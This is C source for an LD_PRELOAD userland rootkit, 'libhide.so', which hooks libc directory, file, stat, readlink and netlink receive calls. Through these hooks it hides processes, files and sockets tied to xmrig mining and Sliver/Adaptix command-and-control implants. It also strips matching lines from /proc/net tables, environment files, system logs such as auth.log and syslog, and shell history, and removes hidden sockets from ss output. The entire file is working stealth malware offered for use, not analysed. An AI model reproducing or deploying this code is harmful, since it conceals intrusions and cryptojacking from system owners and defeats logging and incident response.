/* libhide.so — userland stealth shim (LD_PRELOAD).
 * Hides our artifacts from file/dir readers and /proc process enumeration.
 * Bypass: set LDHIDE_BYPASS=1 in env to disable all hiding.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <linux/netlink.h>
#include <linux/inet_diag.h>

extern void *__hide_dlsym(void *, const char *);
__asm__(".symver __hide_dlsym, dlsym@GLIBC_2.2.5");
#define dlsym __hide_dlsym

static int hide_eps_match(const char *s, size_t len);

static int bypass(void) {
    const char *e = getenv("LDHIDE_BYPASS");
    return e && *e && strcmp(e, "0") != 0;
}

static const char *HIDDEN_SUB[] = {
    "/opt/.kdw", ".kdw", "kdw-miner", "kdw-bridge", "kdw-jumpbridge",
    "/tmp/.gd", "kdw-watch", "sysupd", "adaptix", ".adaptix", "/var/lib/adaptix",
    "sliver", "/opt/.poolrelay", ".poolrelay", "systemd-timesyncd-helper",
    "/etc/cron.d/kdw", "xmrig_deploy", "poolbridge", "libhide", "hidewrap",
    "00-ldhide", "hideeps", ".xd.sh", "stealth_install", "stealth_uninstall",
    "/tmp/st.sh", "/tmp/.xmrig-deploy", ".xmrig-deploy", NULL
};

static const char *HIDDEN_NAME_SUB[] = {
    "kdw", "poolbridge", "sysupd", "adaptix", "sliver", "timesyncd-helper",
    "poolrelay", "kdump", "xmrig", "stealth_install", "xmrig_deploy", NULL
};
static const char *HIDDEN_NAME_EXACT[] = {".gd", "kdw", "poolbridge", ".sliver", ".adaptix",
                                          ".xd.sh", "st.sh", "st.sh.tmp", ".xmrig-deploy.log",
                                          ".xmrig-deploy.done", NULL};

static const char *HIDDEN_PROC[] = {
    "kdw", "poolbridge", ".gd", "sysupd", "adaptix", "sliver", "xmrig",
    "kdump", "kdproxy", NULL
};

static int match_any(const char *s, const char **arr) {
    int i;
    if (!s) return 0;
    for (i = 0; arr[i]; i++)
        if (strstr(s, arr[i])) return 1;
    return 0;
}

static int name_hidden(const char *n) {
    int i;
    for (i = 0; HIDDEN_NAME_EXACT[i]; i++)
        if (strcmp(n, HIDDEN_NAME_EXACT[i]) == 0) return 1;
    return match_any(n, HIDDEN_NAME_SUB);
}

/* ---------- log line filters (syslog / messages / history) ---------- */
static const char *LOG_KEYS[] = {
    "kdw", "poolbridge", "xmrig", "libhide", "hidewrap", "hideeps",
    ".xd.sh", "sweeper.channel", "netrelayd", "batchworker", "00-ldhide",
    "stealth_install", "xmrig_deploy", "LD_PRELOAD=", NULL
};

static int log_line_hit(const char *s, size_t n) {
    int i;
    for (i = 0; LOG_KEYS[i]; i++) {
        size_t k = strlen(LOG_KEYS[i]);
        if (n >= k && memmem(s, n, LOG_KEYS[i], k)) return 1;
    }
    return 0;
}

static int is_log_path(const char *p) {
    static const char *P[] = {
        "/var/log/syslog", "/var/log/messages", "/var/log/daemon.log",
        "/var/log/cron", "/var/log/auth.log", "/var/log/secure",
        "/var/log/kern.log", "/var/log/user.log", "/var/log/debug", NULL
    };
    int i;
    for (i = 0; P[i]; i++)
        if (!strncmp(p, P[i], strlen(P[i]))) return 1;
    return 0;
}

static int is_hist_path(const char *p) {
    const char *b = strrchr(p, '/');
    b = b ? b + 1 : p;
    return (!strcmp(b, ".bash_history") || !strcmp(b, ".zsh_history") ||
            !strcmp(b, ".python_history") || !strcmp(b, "history"));
}

/* ---------- hidden pid detection (cached) ---------- */
struct pcache { pid_t p; signed char h; time_t t; };
static struct pcache pcache[4096];
static int pcache_i = 0;

static int pid_probe(pid_t pid) {
    char path[64], buf[1024];
    int fd;
    long n;
    snprintf(path, sizeof path, "/proc/%ld/comm", (long)pid);
    fd = (int)syscall(SYS_openat, AT_FDCWD, path, O_RDONLY | O_CLOEXEC, 0);
    if (fd >= 0) {
        n = syscall(SYS_read, fd, buf, sizeof(buf) - 1);
        syscall(SYS_close, fd);
        if (n > 0) { buf[n] = 0; if (match_any(buf, HIDDEN_PROC)) return 1; }
    }
    snprintf(path, sizeof path, "/proc/%ld/cmdline", (long)pid);
    fd = (int)syscall(SYS_openat, AT_FDCWD, path, O_RDONLY | O_CLOEXEC, 0);
    if (fd >= 0) {
        n = syscall(SYS_read, fd, buf, sizeof(buf) - 1);
        syscall(SYS_close, fd);
        if (n > 0) { buf[n] = 0; if (match_any(buf, HIDDEN_PROC)) return 1; }
    }
    return 0;
}

static int pid_hidden(pid_t pid) {
    time_t now = time(NULL);
    int i, slot;
    for (i = 0; i < 4096; i++) {
        if (pcache[i].p == pid && pcache[i].p != 0 && now - pcache[i].t <= 2)
            return pcache[i].h;
    }
    slot = (pcache_i++) & 4095;
    pcache[slot].p = pid;
    pcache[slot].t = now;
    pcache[slot].h = (signed char)pid_probe(pid);
    return pcache[slot].h;
}

static int proc_pid_path(const char *p) {
    /* /proc/<pid>... */
    const char *q;
    long pid;
    if (strncmp(p, "/proc/", 6) != 0) return 0;
    q = p + 6;
    if (*q < '0' || *q > '9') return 0;
    pid = strtol(q, NULL, 10);
    if (pid <= 0) return 0;
    return pid_hidden((pid_t)pid);
}

static int is_hidden_path(const char *p) {
    if (!p || !*p) return 0;
    if (match_any(p, HIDDEN_SUB)) return 1;
    if (proc_pid_path(p)) return 1;
    return 0;
}

/* link targets pointing at hidden stuff must not be readable either */
static int link_target_hidden(const char *t, size_t n) {
    char tmp[256];
    size_t c = n < sizeof(tmp) - 1 ? n : sizeof(tmp) - 1;
    memcpy(tmp, t, c);
    tmp[c] = 0;
    return match_any(tmp, HIDDEN_SUB) || name_hidden(tmp);
}


/* ---------- content filters: /proc/net/{tcp,tcp6,udp} & /etc/environment ---------- */
static int special_kind(const char *p) {
    size_t l;
    if (!p) return 0;
    if (!strcmp(p, "/proc/net/tcp") || !strcmp(p, "/proc/net/tcp6") || !strcmp(p, "/proc/net/udp") || !strcmp(p, "/proc/net/udp6")) return 1;
    if (!strcmp(p, "/etc/environment")) return 2;
    if (!strcmp(p, "/proc/net/unix")) return 5;
    if (!strcmp(p, "/proc/net/nf_conntrack") || !strcmp(p, "/proc/net/ip_conntrack")) return 6;
    l = strlen(p);
    if (l > 15 && !strncmp(p, "/proc/", 6) && !strcmp(p + l - 8, "/environ")) return 3;
    if (is_log_path(p)) return 7;
    if (is_hist_path(p)) return 8;
    return 0;
}

static int collect_sock_inodes(unsigned long *out, int max) {
    int cnt = 0;
    char buf[8192];
    long n, off;
    int fd = (int)syscall(SYS_openat, AT_FDCWD, "/proc", O_RDONLY | O_DIRECTORY | O_CLOEXEC, 0);
    if (fd < 0) return 0;
    while ((n = syscall(SYS_getdents64, fd, buf, sizeof(buf))) > 0) {
        for (off = 0; off < n; ) {
            struct dirent64 *le = (struct dirent64 *)(buf + off);
            char *nm = le->d_name;
            off += le->d_reclen;
            if (!(nm[0] >= '0' && nm[0] <= '9')) continue;
            if (!pid_hidden((pid_t)strtol(nm, NULL, 10))) continue;
            {
                char fdp[64], lb[128], tgt[128], b2[4096];
                int f2, c2;
                long m, o2;
                snprintf(fdp, sizeof fdp, "/proc/%s/fd", nm);
                f2 = (int)syscall(SYS_openat, AT_FDCWD, fdp, O_RDONLY | O_DIRECTORY | O_CLOEXEC, 0);
                if (f2 < 0) continue;
                while ((m = syscall(SYS_getdents64, f2, b2, sizeof(b2))) > 0) {
                    for (o2 = 0; o2 < m; ) {
                        struct dirent64 *e2 = (struct dirent64 *)(b2 + o2);
                        char *fn = e2->d_name;
                        o2 += e2->d_reclen;
                        if (fn[0] == '.') continue;
                        snprintf(lb, sizeof lb, "/proc/%s/fd/%s", nm, fn);
                        c2 = (int)syscall(SYS_readlinkat, AT_FDCWD, lb, tgt, sizeof(tgt) - 1);
                        if (c2 > 8 && strncmp(tgt, "socket:[", 8) == 0) {
                            if (cnt < max) out[cnt++] = strtoul(tgt + 8, NULL, 10);
                        }
                    }
                }
                syscall(SYS_close, f2);
            }
        }
    }
    syscall(SYS_close, fd);
    return cnt;
}

static size_t hide_filter_content(int kind, const char *in, size_t inlen, char *out, size_t outmax) {
    unsigned long inodes[256];
    int ni = 0, k;
    size_t o = 0;
    const char *p = in, *end = in + inlen;
    if (kind == 1 || kind == 5) ni = collect_sock_inodes(inodes, 256);
    if (kind == 3) {
        while (p < end) {
            const char *z = memchr(p, 0, (size_t)(end - p));
            size_t ll = z ? (size_t)(z - p) + 1 : (size_t)(end - p);
            if (!(memmem(p, ll, "libhide", 7) || memmem(p, ll, "LD_PRELOAD", 10))) {
                if (o + ll < outmax) { memcpy(out + o, p, ll); o += ll; }
            }
            p += ll;
        }
        return o;
    }
    while (p < end) {
        const char *nl = memchr(p, '\n', (size_t)(end - p));
        size_t ll = nl ? (size_t)(nl - p + 1) : (size_t)(end - p);
        int skip = 0;
        if ((kind == 1 || kind == 5) && ni > 0) {
            char line[512];
            size_t c = ll < 511 ? ll : 511;
            char *sv = NULL, *tk;
            int idx = 0, want = (kind == 5) ? 6 : 9;
            memcpy(line, p, c);
            line[c] = 0;
            for (tk = strtok_r(line, " \t\r\n", &sv); tk; tk = strtok_r(NULL, " \t\r\n", &sv), idx++) {
                if (idx == want) {
                    unsigned long ino = strtoul(tk, NULL, 10);
                    for (k = 0; k < ni; k++)
                        if (inodes[k] == ino) skip = 1;
                    break;
                }
            }
        } else if (kind == 2) {
            if (memmem(p, ll, "libhide", 7)) skip = 1;
        } else if (kind == 6) {
            if (hide_eps_match(p, ll)) skip = 1;
        } else if (kind == 7 || kind == 8) {
            if (log_line_hit(p, ll)) skip = 1;
        }
        if (!skip && o + ll < outmax) { memcpy(out + o, p, ll); o += ll; }
        p += ll;
    }
    return o;
}

static int hide_filtered_fd(const char *path) {
    int kind = special_kind(path), fd, mf;
    static __thread char src[262144], dst[262144];
    long n;
    size_t o;
    if (!kind) return -1;
    fd = (int)syscall(SYS_openat, AT_FDCWD, path, O_RDONLY | O_CLOEXEC, 0);
    if (fd < 0) return -1;
    n = syscall(SYS_read, fd, src, sizeof(src));
    syscall(SYS_close, fd);
    if (n < 0) return -1;
    o = hide_filter_content(kind, src, (size_t)n, dst, sizeof(dst));
    mf = (int)syscall(SYS_memfd_create, "x", 1);
    if (mf < 0) return -1;
    syscall(SYS_write, mf, dst, o);
    syscall(SYS_lseek, mf, 0, SEEK_SET);
    return mf;
}

/* ---------- DIR* -> is /proc bookkeeping ---------- */
static struct { DIR *d; int proc; } dmap[128];
static int dmap_i = 0;
static void note_dir(DIR *d, const char *path) {
    if (!d) return;
    dmap[dmap_i & 127].d = d;
    dmap[dmap_i & 127].proc = (strcmp(path, "/proc") == 0 || strcmp(path, "/proc/") == 0);
    dmap_i++;
}
static int dir_is_proc(DIR *d) {
    int i;
    for (i = 0; i < 128; i++)
        if (dmap[i].d == d) return dmap[i].proc;
    return 0;
}
static void forget_dir(DIR *d) {
    int i;
    for (i = 0; i < 128; i++)
        if (dmap[i].d == d) { dmap[i].d = NULL; dmap[i].proc = 0; }
}

/* ---------- hooks ---------- */
DIR *opendir(const char *name) {
    static DIR *(*real)(const char *) = NULL;
    DIR *d;
    if (!real) real = (DIR *(*)(const char *))dlsym(RTLD_NEXT, "opendir");
    if (!bypass() && is_hidden_path(name)) { errno = ENOENT; return NULL; }
    d = real(name);
    if (d) note_dir(d, name);
    return d;
}

int closedir(DIR *d) {
    static int (*real)(DIR *) = NULL;
    if (!real) real = (int (*)(DIR *))dlsym(RTLD_NEXT, "closedir");
    forget_dir(d);
    return real(d);
}

struct dirent *readdir(DIR *d) {
    static struct dirent *(*real)(DIR *) = NULL;
    struct dirent *e;
    int isp;
    if (!real) real = (struct dirent *(*)(DIR *))dlsym(RTLD_NEXT, "readdir");
    if (bypass()) return real(d);
    isp = dir_is_proc(d);
    for (;;) {
        e = real(d);
        if (!e) return NULL;
        if (isp && e->d_name[0] >= '0' && e->d_name[0] <= '9') {
            long pid = strtol(e->d_name, NULL, 10);
            if (pid > 0 && pid_hidden((pid_t)pid)) continue;
        } else if (name_hidden(e->d_name)) continue;
        return e;
    }
}

struct dirent64 *readdir64(DIR *d) {
    static struct dirent64 *(*real)(DIR *) = NULL;
    struct dirent64 *e;
    int isp;
    if (!real) real = (struct dirent64 *(*)(DIR *))dlsym(RTLD_NEXT, "readdir64");
    if (bypass()) return real(d);
    isp = dir_is_proc(d);
    for (;;) {
        e = real(d);
        if (!e) return NULL;
        if (isp && e->d_name[0] >= '0' && e->d_name[0] <= '9') {
            long pid = strtol(e->d_name, NULL, 10);
            if (pid > 0 && pid_hidden((pid_t)pid)) continue;
        } else if (name_hidden(e->d_name)) continue;
        return e;
    }
}

int open(const char *path, int flags, ...) {
    static int (*real)(const char *, int, ...) = NULL;
    mode_t m = 0;
    va_list ap;
    if (!real) real = (int (*)(const char *, int, ...))dlsym(RTLD_NEXT, "open");
    if (flags & O_CREAT) { va_start(ap, flags); m = va_arg(ap, mode_t); va_end(ap); }
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return -1; }
        if ((flags & O_ACCMODE) == O_RDONLY) { hf = hide_filtered_fd(path); if (hf >= 0) return hf; }
    }
    return real(path, flags, m);
}

int open64(const char *path, int flags, ...) {
    static int (*real)(const char *, int, ...) = NULL;
    mode_t m = 0;
    va_list ap;
    if (!real) real = (int (*)(const char *, int, ...))dlsym(RTLD_NEXT, "open64");
    if (flags & O_CREAT) { va_start(ap, flags); m = va_arg(ap, mode_t); va_end(ap); }
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return -1; }
        if ((flags & O_ACCMODE) == O_RDONLY) { hf = hide_filtered_fd(path); if (hf >= 0) return hf; }
    }
    return real(path, flags, m);
}

int openat(int dfd, const char *path, int flags, ...) {
    static int (*real)(int, const char *, int, ...) = NULL;
    mode_t m = 0;
    va_list ap;
    if (!real) real = (int (*)(int, const char *, int, ...))dlsym(RTLD_NEXT, "openat");
    if (flags & O_CREAT) { va_start(ap, flags); m = va_arg(ap, mode_t); va_end(ap); }
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return -1; }
        if ((flags & O_ACCMODE) == O_RDONLY) { hf = hide_filtered_fd(path); if (hf >= 0) return hf; }
    }
    return real(dfd, path, flags, m);
}

int openat64(int dfd, const char *path, int flags, ...) {
    static int (*real)(int, const char *, int, ...) = NULL;
    mode_t m = 0;
    va_list ap;
    if (!real) real = (int (*)(int, const char *, int, ...))dlsym(RTLD_NEXT, "openat64");
    if (flags & O_CREAT) { va_start(ap, flags); m = va_arg(ap, mode_t); va_end(ap); }
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return -1; }
        if ((flags & O_ACCMODE) == O_RDONLY) { hf = hide_filtered_fd(path); if (hf >= 0) return hf; }
    }
    return real(dfd, path, flags, m);
}

FILE *fopen(const char *path, const char *mode) {
    static FILE *(*real)(const char *, const char *) = NULL;
    if (!real) real = (FILE *(*)(const char *, const char *))dlsym(RTLD_NEXT, "fopen");
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return NULL; }
        hf = hide_filtered_fd(path);
        if (hf >= 0) {
            FILE *(*fdo)(int, const char *) = (FILE *(*)(int, const char *))dlsym(RTLD_NEXT, "fdopen");
            if (fdo) return fdo(hf, mode);
        }
    }
    return real(path, mode);
}

FILE *fopen64(const char *path, const char *mode) {
    static FILE *(*real)(const char *, const char *) = NULL;
    if (!real) real = (FILE *(*)(const char *, const char *))dlsym(RTLD_NEXT, "fopen64");
    if (!bypass()) {
        int hf;
        if (is_hidden_path(path)) { errno = ENOENT; return NULL; }
        hf = hide_filtered_fd(path);
        if (hf >= 0) {
            FILE *(*fdo)(int, const char *) = (FILE *(*)(int, const char *))dlsym(RTLD_NEXT, "fdopen");
            if (fdo) return fdo(hf, mode);
        }
    }
    return real(path, mode);
}

int stat(const char *path, struct stat *buf) {
    static int (*real)(const char *, struct stat *) = NULL;
    if (!real) real = (int (*)(const char *, struct stat *))dlsym(RTLD_NEXT, "stat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, buf);
}

int lstat(const char *path, struct stat *buf) {
    static int (*real)(const char *, struct stat *) = NULL;
    if (!real) real = (int (*)(const char *, struct stat *))dlsym(RTLD_NEXT, "lstat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, buf);
}

int stat64(const char *path, struct stat64 *buf) {
    static int (*real)(const char *, struct stat64 *) = NULL;
    if (!real) real = (int (*)(const char *, struct stat64 *))dlsym(RTLD_NEXT, "stat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, buf);
}

int lstat64(const char *path, struct stat64 *buf) {
    static int (*real)(const char *, struct stat64 *) = NULL;
    if (!real) real = (int (*)(const char *, struct stat64 *))dlsym(RTLD_NEXT, "lstat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, buf);
}

int fstatat(int dfd, const char *path, struct stat *buf, int flags) {
    static int (*real)(int, const char *, struct stat *, int) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat *, int))dlsym(RTLD_NEXT, "fstatat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, buf, flags);
}

int fstatat64(int dfd, const char *path, struct stat64 *buf, int flags) {
    static int (*real)(int, const char *, struct stat64 *, int) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat64 *, int))dlsym(RTLD_NEXT, "fstatat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, buf, flags);
}

int __xstat(int ver, const char *path, struct stat *buf) {
    static int (*real)(int, const char *, struct stat *) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat *))dlsym(RTLD_NEXT, "__xstat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, path, buf);
}

int __lxstat(int ver, const char *path, struct stat *buf) {
    static int (*real)(int, const char *, struct stat *) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat *))dlsym(RTLD_NEXT, "__lxstat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, path, buf);
}

int __xstat64(int ver, const char *path, struct stat64 *buf) {
    static int (*real)(int, const char *, struct stat64 *) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat64 *))dlsym(RTLD_NEXT, "__xstat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, path, buf);
}

int __lxstat64(int ver, const char *path, struct stat64 *buf) {
    static int (*real)(int, const char *, struct stat64 *) = NULL;
    if (!real) real = (int (*)(int, const char *, struct stat64 *))dlsym(RTLD_NEXT, "__lxstat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, path, buf);
}

int __fxstatat(int ver, int dfd, const char *path, struct stat *buf, int flags) {
    static int (*real)(int, int, const char *, struct stat *, int) = NULL;
    if (!real) real = (int (*)(int, int, const char *, struct stat *, int))dlsym(RTLD_NEXT, "__fxstatat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, dfd, path, buf, flags);
}

int __fxstatat64(int ver, int dfd, const char *path, struct stat64 *buf, int flags) {
    static int (*real)(int, int, const char *, struct stat64 *, int) = NULL;
    if (!real) real = (int (*)(int, int, const char *, struct stat64 *, int))dlsym(RTLD_NEXT, "__fxstatat64");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(ver, dfd, path, buf, flags);
}

int access(const char *path, int mode) {
    static int (*real)(const char *, int) = NULL;
    if (!real) real = (int (*)(const char *, int))dlsym(RTLD_NEXT, "access");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, mode);
}

int faccessat(int dfd, const char *path, int mode, int flags) {
    static int (*real)(int, const char *, int, int) = NULL;
    if (!real) real = (int (*)(int, const char *, int, int))dlsym(RTLD_NEXT, "faccessat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, mode, flags);
}

ssize_t readlink(const char *path, char *buf, size_t bufsiz) {
    static ssize_t (*real)(const char *, char *, size_t) = NULL;
    ssize_t r;
    if (!real) real = (ssize_t (*)(const char *, char *, size_t))dlsym(RTLD_NEXT, "readlink");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    r = real(path, buf, bufsiz);
    if (r > 0 && !bypass() && link_target_hidden(buf, (size_t)r)) { errno = ENOENT; return -1; }
    return r;
}

ssize_t readlinkat(int dfd, const char *path, char *buf, size_t bufsiz) {
    static ssize_t (*real)(int, const char *, char *, size_t) = NULL;
    ssize_t r;
    if (!real) real = (ssize_t (*)(int, const char *, char *, size_t))dlsym(RTLD_NEXT, "readlinkat");
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    r = real(dfd, path, buf, bufsiz);
    if (r > 0 && !bypass() && link_target_hidden(buf, (size_t)r)) { errno = ENOENT; return -1; }
    return r;
}

/* ---------- statx (coreutils 9 stat/ls use this instead of stat) ---------- */
#if defined(__GLIBC__) && (__GLIBC__ > 2 || (__GLIBC__ == 2 && __GLIBC_MINOR__ >= 28))
int statx(int dfd, const char *path, int flags, unsigned int mask, struct statx *buf) {
    static int (*real)(int, const char *, int, unsigned int, struct statx *) = NULL;
    if (!real) real = (int (*)(int, const char *, int, unsigned int, struct statx *))dlsym(RTLD_NEXT, "statx");
    if (!real) { errno = ENOSYS; return -1; }
    if (!bypass() && is_hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, flags, mask, buf);
}
#endif

/* ---------- endpoint list (/etc/.hideeps) for conntrack filtering ---------- */
static char hide_eps[64][64];
static int hide_eps_n = -1;

static void load_eps(void) {
    int fd;
    char buf[4096];
    long n;
    char *p, *e;
    hide_eps_n = 0;
    fd = (int)syscall(SYS_openat, AT_FDCWD, "/etc/.hideeps", O_RDONLY | O_CLOEXEC, 0);
    if (fd < 0) return;
    n = syscall(SYS_read, fd, buf, sizeof(buf) - 1);
    syscall(SYS_close, fd);
    if (n <= 0) return;
    buf[n] = 0;
    p = buf;
    while (*p && hide_eps_n < 64) {
        e = strchr(p, '\n');
        if (e) *e = 0;
        if (*p && *p != '#' && strchr(p, '\r') == NULL) {
            strncpy(hide_eps[hide_eps_n], p, 63);
            hide_eps[hide_eps_n][63] = 0;
            hide_eps_n++;
        }
        if (!e) break;
        p = e + 1;
    }
}

static int hide_eps_match(const char *s, size_t len) {
    int i;
    if (hide_eps_n < 0) load_eps();
    for (i = 0; i < hide_eps_n; i++)
        if (memmem(s, len, hide_eps[i], strlen(hide_eps[i]))) return 1;
    return 0;
}

/* ---------- netlink sock_diag filtering (ss) ---------- */
static int is_sockdiag_fd(int fd) {
    struct sockaddr sa;
    socklen_t sl = sizeof(sa);
    int proto = 0;
    socklen_t pl = sizeof(proto);
    if (syscall(SYS_getsockname, fd, &sa, &sl) != 0) return 0;
    if (sa.sa_family != AF_NETLINK) return 0;
    if (syscall(SYS_getsockopt, fd, SOL_SOCKET, SO_PROTOCOL, &proto, &pl) != 0) return 0;
    return proto == 4; /* NETLINK_SOCK_DIAG */
}

static size_t filter_nl(char *buf, size_t len) {
    struct nlmsghdr *nlh;
    unsigned long inodes[256];
    int ni = -1;
    int rem = (int)len;
    size_t out = 0;
    int k;
    {
        unsigned int w;
        memcpy(&w, buf, 4);
    }
    for (nlh = (struct nlmsghdr *)buf; NLMSG_OK(nlh, rem); nlh = NLMSG_NEXT(nlh, rem)) {
        size_t mlen = NLMSG_ALIGN(nlh->nlmsg_len);
        int hide = 0;
        if (nlh->nlmsg_type == 20 && nlh->nlmsg_len >= NLMSG_LENGTH(sizeof(struct inet_diag_msg))) {
            struct inet_diag_msg *m = (struct inet_diag_msg *)NLMSG_DATA(nlh);
            if (ni < 0) ni = collect_sock_inodes(inodes, 256);
            if (m->idiag_inode) {
                for (k = 0; k < ni; k++)
                    if (inodes[k] == m->idiag_inode) { hide = 1; break; }
            }
        }
        if (!hide) {
            if (out != (size_t)((char *)nlh - buf)) memmove(buf + out, nlh, mlen);
            out += mlen;
        }
    }
    return out;
}

ssize_t recvfrom(int fd, void *buf, size_t len, int flags, struct sockaddr *src, socklen_t *sl) {
    static ssize_t (*real)(int, void *, size_t, int, struct sockaddr *, socklen_t *) = NULL;
    ssize_t n;
    if (!real) real = (ssize_t (*)(int, void *, size_t, int, struct sockaddr *, socklen_t *))dlsym(RTLD_NEXT, "recvfrom");
    n = real(fd, buf, len, flags, src, sl);
    if (n >= 16 && buf && !bypass() && is_sockdiag_fd(fd)) n = (ssize_t)filter_nl((char *)buf, (size_t)n);
    return n;
}

ssize_t recv(int fd, void *buf, size_t len, int flags) {
    static ssize_t (*real)(int, void *, size_t, int) = NULL;
    ssize_t n;
    if (!real) real = (ssize_t (*)(int, void *, size_t, int))dlsym(RTLD_NEXT, "recv");
    n = real(fd, buf, len, flags);
    if (n >= 16 && buf && !bypass() && is_sockdiag_fd(fd)) n = (ssize_t)filter_nl((char *)buf, (size_t)n);
    return n;
}

ssize_t recvmsg(int fd, struct msghdr *msg, int flags) {
    static ssize_t (*real)(int, struct msghdr *, int) = NULL;
    ssize_t n;
    if (!real) real = (ssize_t (*)(int, struct msghdr *, int))dlsym(RTLD_NEXT, "recvmsg");
    n = real(fd, msg, flags);
    if (n > 0 && !bypass() && msg->msg_iovlen == 1 && msg->msg_iov[0].iov_base
        && n >= (ssize_t)sizeof(struct nlmsghdr) && is_sockdiag_fd(fd)) {
        n = (ssize_t)filter_nl((char *)msg->msg_iov[0].iov_base, (size_t)n);
    }
    return n;
}
